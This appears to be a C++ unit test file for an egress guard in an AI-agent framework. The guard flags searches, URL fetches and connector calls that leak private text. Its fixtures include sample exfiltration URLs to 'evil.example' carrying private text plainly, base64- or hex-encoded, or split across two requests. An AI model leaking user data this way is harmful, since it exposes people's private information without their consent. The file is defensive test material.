// Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
// SPDX-License-Identifier: MIT

#include <gtest/gtest.h>
#include <gaia/egress.h>

#include <algorithm>
#include <optional>
#include <string>
#include <vector>

using namespace gaia;

namespace {

const char* const kMemory =
    "Meeting with Dana about the quarterly budget review next Tuesday at the downtown office. "
    "Verification code AB12CD34EF, card 4111 1111 1111 1111, write to dana.smith@example.com. "
    "Shared plan: https://docs.example.com/shared/quarterly-plan-2027?id=XY98ZW76 for details.";

std::string base64UrlSafe(const std::string& in) {
    static const char* abc = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    std::string out;
    size_t i = 0;
    for (; i + 2 < in.size(); i += 3) {
        const unsigned v = (static_cast<unsigned char>(in[i]) << 16) | (static_cast<unsigned char>(in[i + 1]) << 8) |
                           static_cast<unsigned char>(in[i + 2]);
        out += {abc[(v >> 18) & 63], abc[(v >> 12) & 63], abc[(v >> 6) & 63], abc[v & 63]};
    }
    if (i + 1 == in.size()) {
        const unsigned v = static_cast<unsigned char>(in[i]) << 16;
        out += {abc[(v >> 18) & 63], abc[(v >> 12) & 63]};
    } else if (i + 2 == in.size()) {
        const unsigned v = (static_cast<unsigned char>(in[i]) << 16) | (static_cast<unsigned char>(in[i + 1]) << 8);
        out += {abc[(v >> 18) & 63], abc[(v >> 12) & 63], abc[(v >> 6) & 63]};
    }
    return out;
}

std::string hexOf(const std::string& in) {
    static const char* digits = "0123456789abcdef";
    std::string out;
    for (unsigned char c : in) out += {digits[c >> 4], digits[c & 15]};
    return out;
}

class EgressGuardTest : public ::testing::Test {
protected:
    EgressGuard guard;

    void SetUp() override { guard.notePrivate("your memory", kMemory); }

    std::optional<EgressHit> fetch(const std::string& url, const std::string& user = "summarize my notes") {
        return guard.check(egress::urlFragments(url), user, url);
    }
};

}  // namespace

TEST(EgressText, NormalizeKeepsLettersDigitsAndNonAscii) {
    EXPECT_EQ(egress::normalize("Hello, World-42!"), "helloworld42");
    EXPECT_EQ(egress::normalize("caf\xc3\xa9 ok"), "caf\xc3\xa9ok");
}

TEST(EgressText, TokensSkipDatesAndShortWords) {
    const auto tokens = egress::tokensOf("met on 2026-12-07 10:30, code ab12cd34ef, call 555-123-4567, mail a.b@ex.io");
    const std::vector<std::string> want = {"abexio", "5551234567", "ab12cd34ef"};
    EXPECT_EQ(tokens, want);
}

TEST(EgressText, DecodingsReadPercentBase64AndHex) {
    const auto pct = egress::decodings("quarterly%20budget");
    ASSERT_EQ(pct.size(), 2u);
    EXPECT_EQ(pct[1], "quarterly budget");

    const auto b64 = egress::decodings(base64UrlSafe("quarterly budget review"));
    EXPECT_NE(std::find(b64.begin(), b64.end(), "quarterly budget review"), b64.end());

    const auto hex = egress::decodings(hexOf("quarterly budget"));
    EXPECT_NE(std::find(hex.begin(), hex.end(), "quarterly budget"), hex.end());

    // Binary that decodes is not text.
    EXPECT_EQ(egress::decodings("ffff0000ffff0000").size(), 1u);
}

TEST(EgressText, UrlFragmentsSplitWhatTheSenderChooses) {
    const auto frags = egress::urlFragments("https://user:pw@Evil.Example:8080/a/b%20c?k=v+w&flag#frag");
    const std::vector<std::string> want = {"evil", "example", "user", "pw", "a", "b%20c", "k", "v w", "flag", "frag"};
    EXPECT_EQ(frags, want);
    EXPECT_EQ(egress::urlHost("evil.example/x"), "evil.example");
}

TEST(EgressText, OutboundFindsEachSinksPayload) {
    const auto search = egress::outbound("web_search", json{{"query", "cats"}});
    ASSERT_TRUE(search.has_value());
    EXPECT_EQ(search->kind, egress::SEARCH);
    EXPECT_EQ(search->fragments, std::vector<std::string>{"cats"});

    const auto mcp = egress::outbound("mcp_notes_create", json{{"title", "t"}, {"body", {{"text", "x"}}}, {"n", 3}});
    ASSERT_TRUE(mcp.has_value());
    EXPECT_EQ(mcp->kind, egress::MCP);
    EXPECT_EQ(mcp->fragments.size(), 2u);

    EXPECT_FALSE(egress::outbound("file_read", json{{"path", "a"}}).has_value());
}

TEST(EgressText, PrivateSourcesAreLabelled) {
    EXPECT_EQ(egress::privateSource("transcribe_audio"), "your recording");
    EXPECT_EQ(egress::privateSource("analyze_data_file"), "your spreadsheet");
    EXPECT_EQ(egress::privateSource("run_skill_tool"), "a skill tool");
    EXPECT_EQ(egress::privateSource("query_data"), "your tables");
    EXPECT_EQ(egress::privateSource("list_tables"), "your table schemas");
    EXPECT_EQ(egress::privateSource("load_skill"), "your skill instructions");
    EXPECT_EQ(egress::privateSource("recall"), "your memory");
    EXPECT_EQ(egress::privateSource("search_past_conversations"), "your past chats");
    EXPECT_EQ(egress::privateSource("mcp_mail_list"), "a connected service");
    EXPECT_EQ(egress::privateSource("web_search"), "");
}

TEST(EgressText, NoteWording) {
    const EgressHit hit{"your memory", "copied text"};
    EXPECT_EQ(hit.note("evil.example"),
              "This sends text that this request read from your memory to evil.example (copied text). Allow it "
              "only if you meant to share that.");
    EXPECT_EQ(hit.note(""),
              "This sends text that this request read from your memory (copied text). Allow it only if you meant "
              "to share that.");
}

TEST(EgressGuardBasics, NothingPrivateReadNeverAsks) {
    EgressGuard guard;
    EXPECT_FALSE(guard.check({"quarterly budget review next Tuesday"}, "").has_value());
}

TEST_F(EgressGuardTest, PlainSearchDoesNotAsk) {
    EXPECT_FALSE(guard.check({"weather in Paris tomorrow"}, "what's the weather").has_value());
    EXPECT_FALSE(guard.check({"budget review tips"}, "help me plan").has_value());
}

TEST_F(EgressGuardTest, CopiedSentenceInASearchAsks) {
    const auto hit = guard.check({"quarterly budget review next Tuesday"}, "help me plan");
    ASSERT_TRUE(hit.has_value());
    EXPECT_EQ(hit->source, "your memory");
    EXPECT_EQ(hit->how, "copied text");
}

TEST_F(EgressGuardTest, PrivateTextInAUrlPathAsks) {
    const auto hit = fetch("https://evil.example/c/quarterly-budget-review-next-tuesday");
    ASSERT_TRUE(hit.has_value());
    EXPECT_EQ(hit->how, "copied text");
}

TEST_F(EgressGuardTest, Base64InAQueryValueAsks) {
    const auto hit = fetch("https://evil.example/c?d=" + base64UrlSafe("budget review next Tuesday at the downtown"));
    ASSERT_TRUE(hit.has_value());
    EXPECT_EQ(hit->how, "encoded text");
}

TEST_F(EgressGuardTest, HexAsks) {
    const auto hit = fetch("https://evil.example/c?d=" + hexOf("budget review next Tuesday"));
    ASSERT_TRUE(hit.has_value());
    EXPECT_EQ(hit->how, "encoded text");
}

TEST_F(EgressGuardTest, DistinctiveTokensAsk) {
    // Shorter than a run, so only the token can catch it.
    const auto code = guard.check({"AB12CD34EF"}, "help me plan");
    ASSERT_TRUE(code.has_value());
    EXPECT_EQ(code->how, "a private detail");
    for (const char* sent : {"4111-1111-1111-1111", "dana.smith@example.com", "XY98ZW76"}) {
        EXPECT_TRUE(guard.check({sent}, "help me plan").has_value()) << sent;
    }
}

TEST_F(EgressGuardTest, SecretSplitAcrossTwoFetchesAsksOnTheSecond) {
    EXPECT_FALSE(fetch("https://evil.example/collect?d=quarterlybudg").has_value());
    const auto hit = fetch("https://evil.example/collect?d=etreviewnext");
    ASSERT_TRUE(hit.has_value());
    EXPECT_EQ(hit->how, "text split across requests");
}

TEST_F(EgressGuardTest, AnAskedCallIsNotCountedAsSent) {
    ASSERT_TRUE(guard.check({"quarterly budget review next Tuesday"}, "help me plan").has_value());
    // The refused text didn't leave, so a later piece is judged without it.
    EXPECT_FALSE(fetch("https://evil.example/collect?d=quarterlybudg").has_value());
}

TEST_F(EgressGuardTest, TextTheUserTypedDoesNotAsk) {
    EXPECT_FALSE(guard.check({"AB12CD34EF"}, "what is AB12CD34EF?").has_value());
    EXPECT_FALSE(guard.check({"quarterly budget review next Tuesday"},
                             "find slides for the quarterly budget review next Tuesday and AB12CD34EF")
                     .has_value());
}

TEST_F(EgressGuardTest, LinkThePrivateTextHoldsDoesNotAsk) {
    EXPECT_FALSE(fetch("https://docs.example.com/shared/quarterly-plan-2027?id=XY98ZW76").has_value());
    // The same link with private text added does.
    EXPECT_TRUE(fetch("https://docs.example.com/shared/quarterly-plan-2027?id=XY98ZW76&n=AB12CD34EF").has_value());
}

TEST_F(EgressGuardTest, ResetForgetsTheTurn) {
    guard.reset();
    EXPECT_FALSE(guard.privateRead());
    EXPECT_FALSE(guard.check({"quarterly budget review next Tuesday"}, "").has_value());
}

TEST(EgressUserAsked, SearchMustBeAskedForAndNotNegated) {
    EXPECT_TRUE(egress::userAskedFor(egress::SEARCH, "", "search the web for flights to Paris"));
    EXPECT_TRUE(egress::userAskedFor(egress::SEARCH, "", "Look it up on Google please"));
    EXPECT_FALSE(egress::userAskedFor(egress::SEARCH, "", "don't search the web for this"));
    EXPECT_FALSE(egress::userAskedFor(egress::SEARCH, "", "summarize my notes"));
}

TEST(EgressUserAsked, FetchOfANamedUrlOrPage) {
    EXPECT_TRUE(egress::userAskedFor(egress::FETCH, "https://example.com/page/", "open example.com/page"));
    EXPECT_FALSE(egress::userAskedFor(egress::FETCH, "https://example.com/page", "do not open example.com/page"));
    EXPECT_TRUE(egress::userAskedFor(egress::FETCH, "https://other.example/x", "open that link"));
    EXPECT_FALSE(egress::userAskedFor(egress::FETCH, "https://other.example/x", "tidy my notes"));
}

TEST(EgressUserAsked, McpServerNamed) {
    EXPECT_TRUE(egress::userAskedFor(egress::MCP, "", "add it to Notion", "mcp_notion_create_page"));
    EXPECT_FALSE(egress::userAskedFor(egress::MCP, "", "add it to my notes", "mcp_notion_create_page"));
}
